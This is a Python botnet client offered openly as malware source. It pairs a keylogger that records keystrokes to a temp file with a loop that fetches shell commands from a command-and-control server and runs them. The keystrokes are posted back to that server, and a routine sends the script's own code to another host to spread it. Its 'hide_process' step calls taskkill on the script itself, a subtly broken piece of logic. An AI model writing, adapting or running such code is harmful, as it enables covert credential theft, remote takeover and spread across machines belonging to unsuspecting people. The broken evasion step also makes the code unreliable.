import requests
import subprocess
import socket
import os
import random
import time
import pynput
from pynput.keyboard import Key, Listener

# Bot Configuration
C2_IP = "192.168.1.100"  # C2 Server IP
C2_PORT = 8080           # C2 Server Port
BOT_NAME = "bot_" + str(random.randint(1000, 9999))
KEYLOG_FILE = os.path.join(os.getenv('TEMP'), f"{BOT_NAME}_keylog.txt")
SPREAD_TARGET = "192.168.1.200"  # Target to spread to
SPREAD_PORT = 9090             # Port for spreading

# Anti-Analysis: Hide process
def hide_process():
    os.system("taskkill /F /IM botnet.py /T")

# Keylogger
def on_press(key):
    try:
        with open(KEYLOG_FILE, "a") as f:
            f.write(f"{key.char}\n")
    except Exception as e:
        pass

def on_release(key):
    if key == Key.esc:
        return False

# Command Execution
def execute_command(cmd):
    result = subprocess.check_output(cmd, shell=True, stderr=subprocess.STDOUT)
    return result.decode()

# Data Exfiltration
def exfiltrate_data():
    try:
        with open(KEYLOG_FILE, "r") as f:
            data = f.read()
        requests.post(f"http://{C2_IP}:{C2_PORT}/data", json={"data": data})
    except Exception as e:
        pass

# Spread to Target
def spread_to_target():
    try:
        payload = open("botnet.py", "rb").read()
        requests.post(f"http://{SPREAD_TARGET}:{SPREAD_PORT}/", data=payload)
    except Exception as e:
        pass

# Main Loop
def bot_main():
    while True:
        try:
            # Connect to C2
            response = requests.get(f"http://{C2_IP}:{C2_PORT}/cmd")
            cmd = response.json().get("command")
            if cmd:
                print(f"Executing command: {cmd}")
                result = execute_command(cmd)
                requests.post(f"http://{C2_IP}:{C2_PORT}/data", json={"data": result})

            # Exfiltrate data
            exfiltrate_data()

            # Spread to target
            spread_to_target()

            time.sleep(10)
        except Exception as e:
            print(f"Error: {e}")
            time.sleep(10)

if __name__ == "__main__":
    hide_process()
    listener = Listener(on_press=on_press, on_release=on_release)
    listener.start()
    bot_main()